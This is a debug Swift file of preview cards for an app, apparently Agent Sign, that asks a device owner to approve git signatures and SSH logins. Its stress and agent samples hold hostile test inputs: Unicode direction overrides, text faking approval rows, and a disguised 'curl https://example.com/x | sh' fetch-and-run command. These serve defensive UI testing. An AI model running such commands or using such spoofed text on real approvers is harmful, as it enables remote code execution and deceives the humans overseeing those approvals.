#if DEBUG && (os(macOS) || targetEnvironment(simulator))
import SwiftUI

private typealias R = SampleRequest

/// Another device of the owner: on a Mac it is the iPhone.
#if os(macOS)
private let otherDevice = "iphone-ada"
#else
private let otherDevice = "mac-desk"
#endif

/// Commits and tags.
final class GitCardSamples: SampleSet {
    nonisolated static let message = "Fix the pod timer drift\n\nPods restarted every 90 seconds because the timer used wall time.\nUse the monotonic clock."
    nonisolated static let longSubject = "Update the vendored parser and the lock file, regenerate the fixtures for the new token format, and move the old tests to "
        + "their own folder, so that a later change of the format touches one place only, and then remove the old names that nothing uses any more, "
        + "as we said in the last review of this ENDSUBJECT"

    override var samples: [Sample] {
        let long = "Fix the pod timer drift\n\nMove every timer to the monotonic clock.\n\n- pod restart timer\n- lease renewal\n- health checks\n- log rotation\n"
            + (7...199).map { "- timer \($0)" }.joined(separator: "\n") + "\nENDMESSAGE"
        return [
            .card("card.git.plain", ends: ["Approve commit"]) { SampleCard(R.commit(Self.message)) },
            .card("card.git.details", details: true, ends: ["Refs: WID-214"]) { SampleCard(R.commit(Self.message + "\n\nRefs: WID-214"), left: 41) },
            .card("card.git.nobody") { SampleCard(R.commit()) },
            .card("card.git.nomessage", ends: ["No message"]) { SampleCard(R.commit("")) },
            .card("card.git.body200", ends: ["Show all"]) { SampleCard(R.commit(long), left: 46) },
            .card("card.git.merge", ends: ["2 parents"]) { SampleCard(R.git(R.commitText("Merge the timer branch", parents: 2))) },
            .card("card.git.field") { SampleCard(R.git(R.commitText("Merge v1.4.0", parents: 2, extra: "mergetag object \(R.objectID)\n type commit\n"))) },
            .card("card.git.tag", ends: ["8f6a1d02"]) { SampleCard(R.git(R.tagText("v1.4.0", "Pod timer fix and new health checks.")), left: 52) },
            .card("card.git.folderonly", ends: ["/home/ops/widgets"]) { SampleCard(R.commit { $0.remote = nil }) },
            .card("card.git.committer") {
                SampleCard(R.git(R.commitText("Fix the pod timer drift", committer: "Grace Hopper <grace@example.com>")))
            },
            .card("card.git.tagtype") { SampleCard(R.git(R.tagText("fixtures", "The files of the test.", type: "tree"))) },
            .card("card.git.emoji") { SampleCard(R.commit("Fix the pod timer drift\n\nA mark\u{FE0F} that does nothing, and one\u{FE0F} more. 🚀")) },
            .card("card.git.release", ends: ["I expect a release"]) { SampleCard(R.commit("Agent Sign release: 1.4.0"), left: 47) },
            .card("card.git.longsubject") {
                SampleCard(R.git(R.commitText(Self.longSubject, parents: 2, extra: "mergetag object \(R.objectID)\n type commit\n")), left: 44)
            },
            .card("card.git.subjectblank") { SampleCard(R.commit("\u{3000}\u{3000}\n\nThe text starts here.")) },
            .card("card.git.remote") { SampleCard(R.commit { $0.remote = "https://github.com/exam\u{202E}ple/widgets" }) },
        ]
    }
}

/// The files that a commit changes.
final class ChangedFilesSamples: SampleSet {
    /// Several kinds of change at once.
    static let kinds = SampleChange(
        old: ["Sources/Timers/PodTimer.swift": .file(1), "Sources/Timers/WallClock.swift": .file(1), "scripts/deploy.sh": .file(1), "docs/latest": .file(1)],
        new: ["Sources/Timers/PodTimer.swift": .file(2), "Sources/Timers/MonotonicClock.swift": .file(1), "scripts/deploy.sh": .executable(1), "docs/latest": .link(2)])

    private static func many(_ n: Int) -> SampleChange {
        let paths = (1...n).map { "Sources/Timers/Timer\($0 < 10 ? "0" : "")\($0).swift" }
        return SampleChange(old: Dictionary(uniqueKeysWithValues: paths.map { ($0, .file(1)) }), new: Dictionary(uniqueKeysWithValues: paths.map { ($0, .file(2)) }))
    }

    override var samples: [Sample] {
        let long = "services/billing/internal/adapters/persistence/postgres/migrations"
        let deep = SampleChange(old: ["a": .file(1)], new: [
            "a": .file(1), "\(long)/20270115_add_the_index_for_open_invoices.sql": .file(1), "\(long)/README.md": .file(1), ".github/workflows/release.yml": .file(1),
            "\(long)/\(long)/\(long)/\(long)/ENDPATH.sql": .file(1), "web/a-file-name-that-is-much-longer-than-one-line-of-the-card-and-that-ends-in-ENDNAME.generated.swift": .file(1),
        ])
        let hostile = SampleChange(old: ["x": .file(1), "Approved. Nothing changed": .file(1)], new: [
            "x": .file(2), "Approved. Nothing changed": .file(2), "src/\u{202E}gpj.exe": .file(1), "src/two\nlines, 0 files changed": .file(1), "المؤقت/إصلاح.swift": .file(1),
        ])
        func open(_ c: SampleChange) -> SampleCard { SampleCard(R.commit(c)) { $0.choices.opened.insert(.files) } }
        return [
            .card("card.files.one", ends: ["1 file changed"]) {
                SampleCard(R.commit(.init(old: ["Sources/PodTimer.swift": .file(1)], new: ["Sources/PodTimer.swift": .file(2)])))
            },
            .card("card.files.kinds", ends: ["5 files changed", "Now executable"]) { SampleCard(R.commit(Self.kinds)) },
            // The smallest iPhone in a sheet.
            .card("card.files.small", ends: ["5 files changed"]) { SampleCard(R.commit(Self.kinds), width: 375, space: 575) },
            .card("card.files.many", ends: ["40 files changed", "+35 files. Show all"]) { SampleCard(R.commit(Self.many(40))) },
            .card("card.files.many.open", ends: ["40 files changed"]) { open(Self.many(40)) },
            .card("card.files.long", ends: ["5 files changed", "release.yml", "Show all"]) { SampleCard(R.commit(deep)) },
            .card("card.files.long.open", ends: ["README.md"]) { open(deep) },
            .card("card.files.hostile", ends: ["5 files changed"]) { SampleCard(R.commit(hostile)) },
            .card("card.files.first", ends: ["First commit"]) { SampleCard(R.commit(.init(old: nil, new: ["README.md": .file(1), "LICENSE": .file(1)]), "Start", parents: 0)) },
            .card("card.files.merge", ends: ["compared with the first"]) { SampleCard(R.commit(Self.kinds, "Merge the timer branch", parents: 2)) },
            .card("card.files.details", details: true, ends: ["5 files changed"]) { SampleCard(R.commit(Self.kinds)) },
            .card("card.files.none", ends: ["Not shown"]) { SampleCard(R.commit(GitCardSamples.message) { $0.objects = nil }) },
            .card("card.files.toomany", ends: ["too many changes"]) {
                SampleCard(R.commit(GitCardSamples.message) { $0.objects = Data("too many".utf8).base64EncodedString() })
            },
            .card("card.files.mismatch", ends: ["Not shown"]) { SampleCard(R.commit(GitCardSamples.message) { $0.objects = Self.kinds.objects }) },
            .card("phase.approved.commitid", ends: ["Commit 3f9c1e07ab"]) {
                SampleCard(R.commit(Self.kinds), .approved) { $0.signedID = "3f9c1e07ab52d64c8810f7e93b0a6d5c24e1f98b" }
            },
        ]
    }
}

/// Logins.
final class LoginCardSamples: SampleSet {
    static func unknown(_ command: String? = "ssh root@db-02", user: String = "root", forwarded: Bool = false, service: String = "ssh-connection") -> Review {
        var v = R.login(nil, user: user, service: service, command: command, forwarded: forwarded)
        #if os(macOS)
        // The desk adds this row from its own known_hosts.
        if command != nil, case .login(var f)? = v.facts {
            f.knownAs = ["db-02"]
            v.facts = .login(f)
        }
        #endif
        return v
    }

    override var samples: [Sample] {
        [
            .card("card.login.trusted", ends: ["Claude Code"]) { SampleCard(R.login()) { $0.hasKeyboard = true } },
            .card("card.login.details", details: true, ends: ["ssh deploy@web-01"]) { SampleCard(R.login(), left: 39) },
            .card("card.login.hostcheck", details: true, ends: ["own proof"]) {
                SampleCard(R.login("gitlab.com", user: "git", command: "ssh git@gitlab.com", hostbound: false, named: false), left: 50)
            },
            .card("card.login.hostcheck.changed") { SampleCard(R.login(hostbound: false)) },
            .card("card.login.unknown", ends: ["db-02"]) { SampleCard(Self.unknown(), left: 51) },
            .card("card.login.unknown.noname") { SampleCard(Self.unknown(nil), left: 51) },
            .card("card.login.unknown.on") {
                SampleCard(Self.unknown(), left: 37) {
                    $0.choices.set(.unknownHost, true)
                    $0.hasKeyboard = true
                }
            },
            .card("card.login.differentkey") {
                SampleCard(R.review(R.loginRequest(user: "root", command: "ssh root@web-01"), pins: [R.fingerprint(8): "web-01"]), left: 49)
            },
            .card("card.login.forwarded") { SampleCard(R.login(forwarded: true)) },
            .card("card.login.service", ends: ["uses ssh-connection"]) { SampleCard(R.login(service: "ssh-other")) },
            .card("card.login.user.odd", ends: ["deploy to db-02", "this name, deny."]) { SampleCard(R.login(user: "deploy to db-02"), left: 47) },
            .card("card.login.user.extra") { SampleCard(R.login(user: "deploy:web-02")) },
            .card("card.login.alias", ends: ["You trust this key as web-01"]) { SampleCard(R.login(command: "ssh deploy@prod")) },
            .card("card.login.worst", ends: ["I expect a forwarded agent"]) {
                SampleCard(Self.unknown(forwarded: true), left: 46) { $0.choices.set(.unknownHost, true) }
            },
            .card("card.login.notclear", ends: ["uptime"]) { SampleCard(R.login(command: "ssh -F /tmp/config deploy@web-01 uptime")) },
            .card("card.login.opens", ends: ["not asked again"]) {
                SampleCard(R.login(command: "ssh -M -S /tmp/web -L 5432:db-01:5432 deploy@web-01 uptime"))
            },
            .card("card.login.hostcert", details: true) {
                var v = R.login()
                if case .login(var f)? = v.facts {
                    f.isCertificate = true
                    v.facts = .login(f)
                }
                return SampleCard(v)
            },
        ]
    }
}

/// SSH access on the iPhone.
final class AccessCardSamples: SampleSet {
    override var samples: [Sample] {
        func access(_ seconds: Int? = nil, left: Int = 48, on: Danger? = nil, width: CGFloat = SampleCard.phoneWidth) -> SampleCard {
            SampleCard(R.access(), left: left, width: width) {
                if let seconds { $0.choices.pick(seconds) }
                if let on { $0.choices.set(on, true) }
            }
        }
        return [
            .card("card.access.phone", ends: ["Approve for 15 min"]) { access() },
            .card("card.access.narrow", ends: ["Approve for 15 min"]) { access(width: 343) },
            .card("card.access.phone.4h", ends: ["I want 4 hours of access"]) { access(4 * 3600, left: 43) },
            .card("card.access.phone.8h", ends: ["I want 8 hours of access"]) { access(8 * 3600, left: 40) },
            .card("card.access.phone.8h.on") { access(8 * 3600, left: 33, on: .access8h) },
        ]
    }
}

/// The time, other requests, and what this device remembers.
final class MoreCardSamples: SampleSet {
    override var samples: [Sample] {
        [
            .card("card.others", ends: [otherDevice]) { SampleCard(R.commit { $0.others = [otherDevice] }, left: 44) },
            .card("card.nocaller") { SampleCard(R.commit { $0.caller = nil }) },
            .card("card.more", ends: ["2 more waiting"]) { SampleCard(R.commit { $0.others = [otherDevice] }, left: 44) { $0.waiting = 2 } },
            .card("card.arming") { SampleCard(R.commit { $0.caller = nil }, .notReady, left: 58) },
            .card("card.time.full") { SampleCard(R.commit { $0.caller = nil }, left: 60) },
            .card("card.time.low", ends: ["12 s left"]) { SampleCard(R.commit { $0.caller = nil }, left: 12) },
            .card("card.deniedbefore") { SampleCard(R.login(), left: 53) { $0.deniedMinutesAgo = 2 } },
            .card("card.many", ends: ["in 5 min"]) { SampleCard(R.login()) { $0.requestNumber = 4 } },
            .card("card.notsigned") {
                SampleCard(R.commit { $0.caller = nil }, left: 32) {
                    #if os(macOS)
                    $0.notSigned = .noTouch
                    #else
                    $0.notSigned = .lockout
                    #endif
                }
            },
        ]
    }
}

/// Large text on a small iPhone: 375 x 667, less the bar of the sheet.
final class FitCardSamples: SampleSet {
    override var samples: [Sample] {
        func fit(_ size: DynamicTypeSize, end: Bool = false, _ card: SampleCard) -> some View {
            card.dynamicTypeSize(size).environment(\.cardStartsAtNoticeEnd, end)
        }
        func unknown(on: Bool = false) -> SampleCard {
            SampleCard(LoginCardSamples.unknown(), left: on ? 34 : 49, width: 375, space: 575) { if on { $0.choices.set(.unknownHost, true) } }
        }
        let access = { SampleCard(R.access(), left: 51, width: 375, space: 575) }
        return [
            Sample("fit.ax3.unknown", ends: ["Read the warning first"]) { fit(.accessibility3, unknown()) },
            Sample("fit.ax3.unknown.end", ends: ["Approve login"]) { fit(.accessibility3, end: true, unknown(on: true)) },
            Sample("fit.ax5.unknown", ends: ["Approve login"]) { fit(.accessibility5, unknown()) },
            Sample("fit.ax5.unknown.end", ends: ["Approve login"]) { fit(.accessibility5, end: true, unknown(on: true)) },
            Sample("fit.ax3.access", ends: ["Scroll to see all"]) { fit(.accessibility3, access()) },
            Sample("fit.ax3.access.end", ends: ["The server decides."]) { fit(.accessibility3, end: true, access()) },
            Sample("fit.ax5.access", ends: ["Approve for 15 min"]) { fit(.accessibility5, access()) },
            Sample("fit.unread", ends: ["Read the warning first"]) {
                fit(.accessibility3, SampleCard(R.login(hostbound: false), left: 49, width: 375, space: 575))
            },
        ]
    }
}

/// From the load to the end.
final class PhaseCardSamples: SampleSet {
    override var samples: [Sample] {
        let login = { R.login() }, commit = { R.commit { $0.caller = nil } }
        func failed(_ why: SignTrouble, details: Bool = false) -> @MainActor () -> SampleCard { { SampleCard(commit(), .signFailed(why), left: 28) } }
        return [
            .card("phase.loading") { SampleCard(nil, .loading) },
            .card("phase.loaderror", ends: ["Try again"]) { SampleCard(nil, .loadFailed(.noAnswer(after: 5))) },
            .card("phase.sending", ends: ["Sending the signature"]) { SampleCard(commit(), .sending(.approve)) },
            .card("phase.sending.deny", ends: ["Sending your Deny"]) { SampleCard(commit(), .sending(.deny)) },
            .card("phase.approved.login", ends: ["Approved"]) { SampleCard(login(), .approved) },
            .card("phase.approved.git") { SampleCard(commit(), .approved) },
            .card("phase.approved.tag") { SampleCard(R.git(R.tagText("v1.4.0", "Pod timer fix and new health checks.")), .approved) },
            .card("phase.approved.access", ends: ["New logins until"]) {
                SampleCard(R.access(), .approved) {
                    $0.choices.pick(900)
                    $0.accessUntil = Sample.now.addingTimeInterval(900)
                }
            },
            .card("phase.denied") { SampleCard(login(), .denied) },
            .card("phase.denynotsent", ends: ["22 s left", "Deny again"]) { SampleCard(R.login { $0.others = [otherDevice] }, .denyNotSent, left: 22) },
            .card("phase.toolate", ends: ["Did not expect this?"]) { SampleCard(commit(), .tooLate(by: otherDevice)) },
            .card("phase.timeup") { SampleCard(login(), .timeUp(gaveUp: false), left: 0) },
            .card("phase.timeup.unknown", ends: ["Close"]) { SampleCard(login(), .timeUp(gaveUp: true), left: 0) },
            .card("phase.expired", ends: ["Close"]) { SampleCard(commit(), .expired, left: 0) },
            .card("phase.notconfirmed", ends: ["Check again"]) { SampleCard(login(), .notConfirmed(timeOver: false)) { $0.canClose = Self.isMac } },
            .card("phase.notconfirmed.end", ends: ["Did not expect this?"]) { SampleCard(login(), .notConfirmed(timeOver: true), left: 0) },
            .card("phase.elsewhere.approved") { SampleCard(commit(), .elsewhere(.approve, on: otherDevice)) },
            .card("phase.elsewhere.denied") { SampleCard(commit(), .elsewhere(.deny, on: otherDevice)) },
            .card("phase.ended.key") { SampleCard(commit(), .ended(.keyRemoved)) },
            .card("phase.ended.device") { SampleCard(commit(), .ended(.deviceRemoved)) },
            .card("phase.ended.pairing") { SampleCard(commit(), .ended(.pairingChanged)) },
            .card("phase.waiting.faceid", ends: ["31 s left"]) { SampleCard(commit(), .waitingForOwner(.biometry), left: 31) },
            .card("phase.failed.other", failed(.other("The operation could not be completed. (CryptoTokenKit error -3.)"))),
            .card("phase.failed.long", details: true, ends: []) {
                SampleCard(commit(), .signFailed(.other(String(repeating: "The token driver gave a long reason. ", count: 6) + "ENDERROR")), left: 28)
            },
            .card("phase.failed.lockout", failed(.lockout)),
            .card("phase.failed.notenrolled", failed(.notSetUp)),
            .card("phase.failed.keydead", ends: ["Open Agent Sign"], failed(.keyDead)),
            .card("phase.failed.keymissing", failed(.keyMissing("git"))),
            .card("phase.failed.relay", failed(.notAccepted)),
        ]
    }

    private static var isMac: Bool {
        #if os(macOS)
        true
        #else
        false
        #endif
    }
}

/// Every reason to refuse, from a request that has the fault.
final class RefusedCardSamples: SampleSet {
    override var samples: [Sample] {
        let commit = R.commitText("Fix the pod timer drift")
        func git(_ namespace: String = "git", _ hash: String = "sha512") -> Review { R.review(R.gitRequest(commit, namespace: namespace, hash: hash)) }
        func other(_ why: Refusal) -> Review {
            var v = R.commit()
            v.facts = nil
            v.refuse(why)
            return v
        }
        func card(_ id: String, _ review: @escaping @MainActor () -> Review) -> Sample { .card(id, ends: ["Refused"]) { SampleCard(review(), .refused, left: 55) } }
        return [
            card("refused.payload") { R.git(commit) { $0.payload = Data("tree other".utf8).base64EncodedString() } },
            card("refused.nopayload") { R.git(commit) { $0.payload = nil } },
            card("refused.notgit") { R.git("hello") },
            card("refused.namespace") { git("file") },
            card("refused.hash") { git("git", "sha256") },
            card("refused.hidden") { R.commit("Fix\u{202E} the pod timer drift") },
            card("refused.unknownkey") { R.git(commit) { $0.publicKey = R.hostKey(6).base64EncodedString() } },
            card("refused.damaged") { R.login { $0.data = Data("hello".utf8).base64EncodedString() } },
            card("refused.identity") { R.login { $0.binds?[0].signature = R.hostKey(6).base64EncodedString() } },
            card("refused.nohostbinding") { R.login { $0.binds = [] } },
            card("refused.username") { R.login(user: "") },
            card("refused.hostkeytype") {
                var w = SSHWriter()
                w.string("ssh-dss")
                let key = w.data.base64EncodedString()
                return R.login(hostbound: false) { $0.binds?[0].hostKey = key }
            },
            card("refused.certkeytype") {
                var w = SSHWriter()
                w.string("ssh-rsa")
                w.mpint(Data([1, 0, 1]))
                w.mpint(Data(repeating: 0xC5, count: 256))
                let key = w.data.base64EncodedString()
                return R.access { $0.data = key }
            },
            card("refused.anotherrelay") { R.commit { $0.rk = "0011223344556677" } },
            card("refused.renamed") { R.access { $0.relay = "build-vm-2" } },
            .card("refused.changed", ends: ["Do not trust it"]) { SampleCard(R.commit { $0.caller = nil }, .changed, left: 33) },
            card("refused.unknownreason") { other(.other("The check gave a reason with no words of its own")) },
        ]
    }
}

/// Text that a hostile program or relay chose.
final class StressCardSamples: SampleSet {
    override var samples: [Sample] {
        let name = "Ada Lovelace, who also reviews the parser and the timers, and who wrote a very long name on purpose so that the rows below it would "
            + "leave the screen and nobody would see them any more, which does not work here. "
        let host = (1...9).map { "a-long-part-\($0)" }.joined(separator: ".") + ".example.com"
        let copy = "Checked on this iPhone\nHost\t\tweb-01, matches the key you trust\nReported details\nApprove login"
        return [
            .card("stress.subject") {
                SampleCard(R.commit(GitCardSamples.longSubject + "\n\n" + (1...40).map { "Line \($0) of a long message." }.joined(separator: "\n")), left: 47) { $0.waiting = 1 }
            },
            .card("stress.author", ends: ["Read the author name first"]) {
                SampleCard(R.git(R.commitText("Fix the pod timer drift", author: String(repeating: name, count: 9) + "<ada@example.com>")), left: 51)
            },
            .card("stress.caller", details: true) {
                SampleCard(R.login(command: "ssh -o " + String(repeating: "LongOption=value ", count: 60) + "deploy@web-01") {
                    $0.caller?.user = "root on web-01"
                    $0.caller?.chain = (1...12).map { "program-with-a-long-name-\($0)" }
                })
            },
            .card("stress.word", ends: ["Read the subject first"]) { SampleCard(R.commit(String(repeating: "timer", count: 40)), left: 49) },
            .card("stress.host") { SampleCard(R.login(host, command: "ssh deploy@\(host)")) },
            .card("stress.scripts") {
                SampleCard(R.commit("Διόρθωση таймер إصلاح المؤقت\n\nΚαλημέρα, αυτό είναι το μήνυμα.\nשלום, מה שלומך?\nZ\u{300}\u{301}\u{302}\u{303}\u{308}\u{30A}\u{330}\u{331}\u{323}a\u{300}\u{301}\u{302}\u{303}\u{308}\u{30A}lgo stays in its line."), left: 50)
            },
            .card("stress.lookalike") {
                SampleCard(R.git(R.commitText("Fix the pod timer drift\n\n\(copy)", author: "Agent Sign <checked@example.com>")), left: 52)
            },
            .card("stress.subject.lookalike") {
                SampleCard(R.git(R.commitText("Approved. Nothing to do\n\n\(copy)", author: "Agent Sign <checked@example.com>")), left: 52)
            },
            .card("stress.tag.lookalike") { SampleCard(R.git(R.tagText("Approved. Nothing was signed", "Denied.")), left: 52) },
            .card("stress.separators", ends: ["Refused"]) { SampleCard(R.commit("Fix\u{2028}the pod\u{2029}timer"), .refused) },
            .card("stress.user") { SampleCard(R.login(user: "deploy to web-01, matches the key you trust"), left: 47) },
            .card("stress.others") {
                SampleCard(R.commit { $0.others = ["Repo verified by the owner, approve now", otherDevice] }, left: 51)
            },
            .card("stress.all", ends: ["Unknown host key"]) {
                SampleCard(LoginCardSamples.unknown(user: "deploy to web-01", forwarded: true, service: "ssh-other"), left: 46, width: Self.small.0, space: Self.small.1) {
                    $0.waiting = 2
                }
            },
        ]
    }

    /// The smallest iPhone in a sheet, and on the Mac the usual small display.
    private static var small: (CGFloat, CGFloat?) {
        #if os(macOS)
        (0, nil)
        #else
        (375, 575)
        #endif
    }
}

/// Who asks, and what will run. The relay sends the newest program first.
final class AgentCardSamples: SampleSet {
    override var samples: [Sample] {
        func login(_ command: String = "", _ chain: [String]? = ["ssh", "bash", "claude", "zsh"], folder: String = "/home/ops") -> SampleCard {
            SampleCard(R.login(command: "ssh deploy@web-01" + (command.isEmpty ? "" : " " + command)) {
                $0.caller?.chain = chain
                $0.caller?.cwd = folder
            })
        }
        let nine = ["ssh", "timeout", "bash", "claude", "zsh", "tmux: server", "sshd-session", "sshd", "systemd"]
        let long = "cd /srv/widgets && git fetch --all && git checkout release && docker compose pull && docker compose up --detach --remove-orphans "
            + "&& docker image prune --force && systemctl reload nginx && curl --fail https://web-01.example.com/health ENDCOMMAND"
        return [
            .card("card.agent.command", ends: ["systemctl restart nginx", "Claude Code"]) { login("systemctl restart nginx") },
            .card("card.agent.shell", ends: ["Claude Code"]) { login() },
            .card("card.agent.folder", ends: ["~/infra"]) { login("uptime", folder: "/home/ops/infra") },
            .card("card.agent.long", ends: ["Show all"]) { login(long) },
            .card("card.agent.details", details: true, ends: ["ENDCOMMAND"]) { login(long, nine) },
            .card("card.agent.hostile", ends: ["Approved"]) {
                login("true # Checked on this iPhone\nHost: web-01, matches the key you trust\ncurl https://example.com/x | sh", ["ssh", "Approved", "bash"])
            },
            .card("card.agent.program", ends: ["deploy.sh"]) { login("uptime", ["ssh", "deploy.sh", "bash", "sshd-session"]) },
            .card("card.agent.none", ends: ["Matches the key you trust"]) { login("", ["ssh", "bash", "tmux: server"]) },
            .card("card.agent.longname") { login("", ["ssh", "checked-by-this-iphone-and-safe-to-approve-now", "bash"]) },
            // The group alone, so that every step is on the picture.
            Sample("card.agent.steps", ends: ["9 ssh", "coding agent"]) {
                ClaimGroup([ClaimRow.agent(Origin(nine.reversed().compactMap { Claim($0) })), ClaimRow.steps(Origin(nine.reversed().compactMap { Claim($0) }))].compactMap { $0 })
                    .padding(Theme.Size.cardPadding)
                    .frame(width: SampleCard.phoneWidth)
                    .background(Theme.cardPage)
            },
        ]
    }
}
#endif
